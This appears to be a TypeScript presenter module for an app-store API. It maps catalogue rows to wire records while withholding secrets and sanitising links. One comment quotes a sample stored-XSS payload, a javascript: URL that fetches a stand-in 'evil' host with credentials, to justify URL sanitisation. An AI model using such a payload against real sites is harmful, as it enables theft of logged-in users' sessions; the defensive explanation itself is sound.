import { sanitizeHttpUrl } from '@nessie/schemas'
import type {
  AppCapabilities,
  AppCategory,
  AppConnectionStatus,
  AppConnectionSummaryRecord,
  AppDetailRecord,
  AppDistribution,
  AppAgentAccessRecord,
  AppLockRecord,
  AppLockState,
  AppSource,
  AppSummaryRecord,
  AppAuthMethod,
  AppTrustLevel,
  CatalogClassification,
  LockedAppRecord,
  McpCatalogStatus,
  McpCatalogVisibility,
  NessieAppKind,
} from '@nessie/schemas'

import { connectionFieldSetOfTransport } from '../connection-fields.js'
import { isManagedIntegrationCatalogRecord } from '../managed-products.js'
import { effectiveNessieApproval, effectiveNessieAuthorship } from '../owned-catalog/material.js'
import type { CatalogLock, CatalogLockScope } from '../mcp-catalog-effective-lock.js'
import { deriveAppCardState } from './app-card-state.js'
import { appIconIsResolvable } from './app-icon-resolve.js'

/**
 * The projection of an `McpCatalogEntry` onto the App Store wire contract.
 *
 * Two independent guarantees keep a secret out of `/api/v1/integrations/apps`, because one is
 * a habit and two is a rule:
 *
 * 1. `STORE_CATALOG_SELECT` is the store's content column list. The custom
 *    app Manage decision separately reads only owner, organisation and source.
 *    Neither read names `authConfig`, `defaultTransportConfig`, `sourceUrl`,
 *    `signature`, or credential-bearing field. It retains `iconUrl` solely as
 *    a private "one declared icon exists" signal for lazy local resolution.
 * 2. Every record below is assembled field by field. Nothing spreads a row, so
 *    a column added to the catalogue later cannot ride out on the wire by
 *    default. This mirrors `api/src/routes/mcp/catalog-response.ts`, which
 *    redacts because it must return the whole connector row; the store never
 *    needs the whole row, so it declines to load it.
 *
 * `iconUrl` is a Nessie-served path or nothing. The upstream
 * `mcp_catalog_entries.icon_url` is provenance only: rendering it would have
 * every member's browser announce itself to a third-party host — and fetch
 * untrusted SVG — the moment the store opens.
 */

export const STORE_CATALOG_SELECT = {
  id: true,
  // Internal-only curation identity. The presenter does not emit it.
  registryName: true,
  name: true,
  label: true,
  description: true,
  slug: true,
  displayName: true,
  shortDescription: true,
  longDescription: true,
  vendor: true,
  websiteUrl: true,
  documentationUrl: true,
  repositoryUrl: true,
  // Never emitted: this only tells `appIconUrl` whether its local resolver has
  // a publisher-declared candidate when the app has no website.
  iconUrl: true,
  iconAttachmentId: true,
  iconResolvedAt: true,
  primaryCategory: true,
  categories: true,
  tags: true,
  aliases: true,
  trustLevel: true,
  nessieApproved: true,
  madeByNessie: true,
  ownedCatalogId: true,
  ownedCatalogMaterialDigest: true,
  ownedCatalogEvidence: true,
  ownedCatalogLifecycle: true,
  distribution: true,
  // The auth METHOD only — never `authConfig`, which holds the client id and
  // any static secret. A person deserves to know "this will open a sign-in"
  // versus "this needs a key" BEFORE they press Connect, and that is one enum
  // value; the configuration behind it stays server-side like every other
  // credential fact this presenter refuses to emit.
  authMethod: true,
  // Read only to find an app's declared connection fields
  // (`connectionFieldSetOfTransport`); the transport itself is never emitted.
  defaultTransportConfig: true,
  appSource: true,
  // Which kind of Nessie app the row is, from the manifest sync; the trust state reads it.
  nessieAppKind: true,
  featured: true,
  featuredOrder: true,
  toolCount: true,
  resourceCount: true,
  promptCount: true,
  // The flag half of the effective lock. Whether an app is locked for the
  // caller is `effectiveCatalogLocks`' answer, never this column read alone.
  locked: true,
  lockedAt: true,
  lockedBy: true,
  status: true,
  // Read by `isManagedIntegrationCatalogRecord`, never rendered.
  visibility: true,
  organizationId: true,
  integratedProducts: { select: { slug: true } },
} as const

export type StoreCatalogRow = {
  id: string
  registryName: string | null
  name: string
  label: string
  description: string
  slug: string | null
  displayName: string | null
  shortDescription: string | null
  longDescription: string | null
  vendor: string | null
  websiteUrl: string | null
  documentationUrl: string | null
  repositoryUrl: string | null
  /** Raw upstream URL; presenter-only and never part of the wire contract. */
  iconUrl: string | null
  iconAttachmentId: string | null
  iconResolvedAt: Date | null
  primaryCategory: AppCategory
  categories: AppCategory[]
  tags: string[]
  aliases: string[]
  trustLevel: AppTrustLevel
  /** Server-authored; read for connection fields, never presented. */
  defaultTransportConfig?: unknown
  nessieApproved?: boolean
  madeByNessie?: boolean
  ownedCatalogId?: string | null
  ownedCatalogMaterialDigest?: string | null
  ownedCatalogEvidence?: unknown
  ownedCatalogLifecycle?: string | null
  distribution: AppDistribution
  authMethod: AppAuthMethod
  appSource: AppSource
  nessieAppKind?: NessieAppKind | null
  featured: boolean
  featuredOrder: number | null
  toolCount: number | null
  resourceCount: number | null
  promptCount: number | null
  locked: boolean
  lockedAt: Date | null
  lockedBy: string | null
  status: McpCatalogStatus
  visibility: McpCatalogVisibility
  organizationId: string | null
  integratedProducts: Array<{ slug: string }>
}

export type AppPresentationContext = {
  classification?: CatalogClassification
  connectionStatuses: readonly AppConnectionStatus[]
  /**
   * Every lock in force for the caller's organisation (`loadCatalogLocks`):
   * the entry's flag or the organisation's own row. `locked` on the wire is
   * this list being non-empty, so a card and the install gate agree.
   */
  locks: readonly CatalogLock[]
  serverUnreachable: boolean
  /** A built-in app's Integrations page (`loadBuiltinApps`); absent for every other app. */
  integrationPath?: string | null
  /** A built-in Google product the operator has not enabled (`builtinAppsNotEnabled`). */
  operatorNotEnabled?: boolean
}

/** Where the icon bytes are served from once one has been cached locally. */
/**
 * Where the client asks for this app's icon, or null for a monogram.
 *
 * The path is named whenever an icon is *still possible*, not only when one is
 * already cached: the route resolves lazily on first view, so naming it only
 * for cached rows would mean nothing ever got a first view. A row whose
 * resolution has already been attempted and found nothing goes back to null,
 * which is what stops the grid re-asking on every paint.
 */
export const appIconUrl = (row: StoreCatalogRow): string | null =>
  (row.appSource === 'nessie' && row.nessieAppKind) || appIconIsResolvable(row) ? `/api/v1/integrations/apps/${row.id}/icon` : null

/**
 * Icon path only when bytes are already ready to serve locally (built-in
 * Nessie app artwork or a cached icon attachment). Global Search uses this so
 * uncached registry apps render their monogram immediately instead of firing
 * 404 icon probes.
 */
export const readyAppIconUrl = (
  row: Pick<StoreCatalogRow, 'id' | 'appSource' | 'nessieAppKind' | 'iconAttachmentId'>,
): string | null =>
  (row.appSource === 'nessie' && row.nessieAppKind) || row.iconAttachmentId !== null
    ? `/api/v1/integrations/apps/${row.id}/icon`
    : null

const connectionFieldsOf = (transport: unknown): Pick<AppSummaryRecord, 'connectionFields' | 'fieldsBeforeConnect'> => {
  const { fields, remoteAddress } = connectionFieldSetOfTransport(transport)
  return fields.length ? { connectionFields: [...fields], ...(remoteAddress ? { fieldsBeforeConnect: true } : {}) } : {}
}

export const presentAppSummary = (
  row: StoreCatalogRow,
  context: AppPresentationContext,
): AppSummaryRecord => {
  const approval = effectiveNessieApproval(row)
  return {
    id: row.id,
    slug: row.slug,
    name: row.name,
    displayName: row.displayName ?? row.label,
    shortDescription: row.shortDescription ?? row.description,
    vendor: row.vendor,
    iconUrl: appIconUrl(row),
    primaryCategory: row.primaryCategory,
    categories: row.categories,
    tags: row.tags,
    aliases: row.aliases,
    trustLevel: row.trustLevel,
    classification: context.classification ?? 'public_unverified',
    nessieApproved: Boolean(approval),
    madeByNessie: effectiveNessieAuthorship(row),
    nessieApproval: approval,
    distribution: row.distribution,
    authMethod: row.authMethod,
    // What a person enters besides the credential, declared by reviewed code; absent means none.
    ...connectionFieldsOf(row.defaultTransportConfig),
    appSource: row.appSource,
    nessieApp: row.nessieAppKind ?? null,
    featured: row.featured,
    featuredOrder: row.featuredOrder,
    toolCount: row.toolCount,
    resourceCount: row.resourceCount,
    promptCount: row.promptCount,
    managedByIntegration: isManagedIntegrationCatalogRecord(
      row,
      row.integratedProducts.map((product) => product.slug),
    ),
    locked: context.locks.length > 0,
    connectionCount: context.connectionStatuses.length,
    state: deriveAppCardState(
      {
        blocked: row.trustLevel === 'blocked',
        deprecated: row.status === 'deprecated'
          || Boolean(row.ownedCatalogId && row.ownedCatalogLifecycle !== 'active'),
        locked: context.locks.length > 0,
        serverUnreachable: context.serverUnreachable,
      },
      context.connectionStatuses,
    ),
    ...(row.distribution === 'builtin' && context.integrationPath ? { integrationPath: context.integrationPath } : {}),
    ...(row.distribution === 'builtin' && context.operatorNotEnabled ? { operatorNotEnabled: true as const } : {}),
  }
}

export type CapabilityRow = {
  label: string
  description: string
}

/**
 * What the app can do, in the store's vocabulary. The human label is the
 * capability's name here — the registry `toolId` is `mcp:<instanceId>:<tool>`,
 * and an instance id is one of the things this surface must never render.
 * Two accounts of the same app project the same tools, so identical labels
 * collapse to one row.
 */
export const presentAppCapabilities = (
  rows: readonly CapabilityRow[],
): AppCapabilities => {
  const byLabel = new Map<string, string>()
  for (const row of rows) {
    if (!byLabel.has(row.label)) byLabel.set(row.label, row.description)
  }
  return {
    tools: [...byLabel.entries()]
      .map(([name, description]) => ({ name, description }))
      .sort((a, b) => a.name.localeCompare(b.name)),
  }
}

/**
 * A lock as the store shows it. An instance lock's author is withheld: it may
 * be a person in another organisation, and a member-readable surface never
 * names one — who may lift it is what the scope already says.
 */
export const presentAppLocks = (locks: readonly CatalogLock[]): AppLockRecord[] =>
  locks.map((lock) => ({
    scope: lock.scope,
    lockedAt: lock.lockedAt?.toISOString() ?? null,
    lockedBy: lock.scope === 'instance' ? null : lock.lockedBy,
  }))

/** What locks the app and which of those locks this caller may change. */
export const presentAppLockState = (
  locks: readonly CatalogLock[],
  lockScopes: readonly CatalogLockScope[],
): AppLockState => ({
  canLock: lockScopes.length > 0,
  locks: presentAppLocks(locks),
  lockScopes: [...lockScopes],
})

/** One row of the locked-apps list: the card's summary and its lock state. */
export const presentLockedApp = (
  row: StoreCatalogRow,
  context: AppPresentationContext & { lockScopes: readonly CatalogLockScope[] },
): LockedAppRecord => ({
  ...presentAppSummary(row, context),
  ...presentAppLockState(context.locks, context.lockScopes),
})

export type AppDetailContext = AppPresentationContext & {
  canCurate?: boolean
  canEditTransport: boolean
  agentsWithAccess: AppAgentAccessRecord[]
  capabilities: AppCapabilities
  connections: AppConnectionSummaryRecord[]
  /**
   * The locks the caller may set or lift (`catalogLockScopes`), empty for an
   * app a product manages. The page's `canLock` is this being non-empty.
   */
  lockScopes: readonly CatalogLockScope[]
  /**
   * The non-MCP way this app is also used, when it has one. Decided by the
   * caller from the live adapter registry, so the store renders a decision
   * rather than inferring one from a slug.
   */
  setupSurface?: AppDetailRecord['setupSurface']
}

/**
 * `websiteUrl`, `documentationUrl` and `repositoryUrl` are rendered as `href`
 * on the detail page, and their delivery vector is a registry record nobody
 * wrote by hand: `javascript:fetch('https://evil',{credentials:'include'})` in
 * `websiteUrl` is stored XSS in an authenticated admin origin. Ingestion
 * refuses such a value on the way in (`registry/registry-mapper.ts`) and the
 * wire schema constrains it; the same `sanitizeHttpUrl` refuses it on the way
 * out, because rows already in the table predate both gates and the connector
 * catalog surface writes the same three columns. An unparseable or relative
 * value is dropped rather than repaired — a link this surface cannot vouch for
 * is a link it does not offer.
 */
export const presentAppDetail = (
  row: StoreCatalogRow,
  context: AppDetailContext,
): AppDetailRecord => ({
  ...presentAppSummary(row, context),
  availableForNewConnections: row.status !== 'deprecated' && row.trustLevel !== 'blocked'
    && (!row.ownedCatalogId || row.ownedCatalogLifecycle === 'active'),
  canEditTransport: context.canEditTransport,
  canCurate: context.canCurate ?? false,
  longDescription: row.longDescription,
  websiteUrl: sanitizeHttpUrl(row.websiteUrl),
  documentationUrl: sanitizeHttpUrl(row.documentationUrl),
  repositoryUrl: sanitizeHttpUrl(row.repositoryUrl),
  capabilities: context.capabilities,
  connections: context.connections,
  agentsWithAccess: context.agentsWithAccess,
  ...presentAppLockState(context.locks, context.lockScopes),
  setupSurface: context.setupSurface ?? null,
})
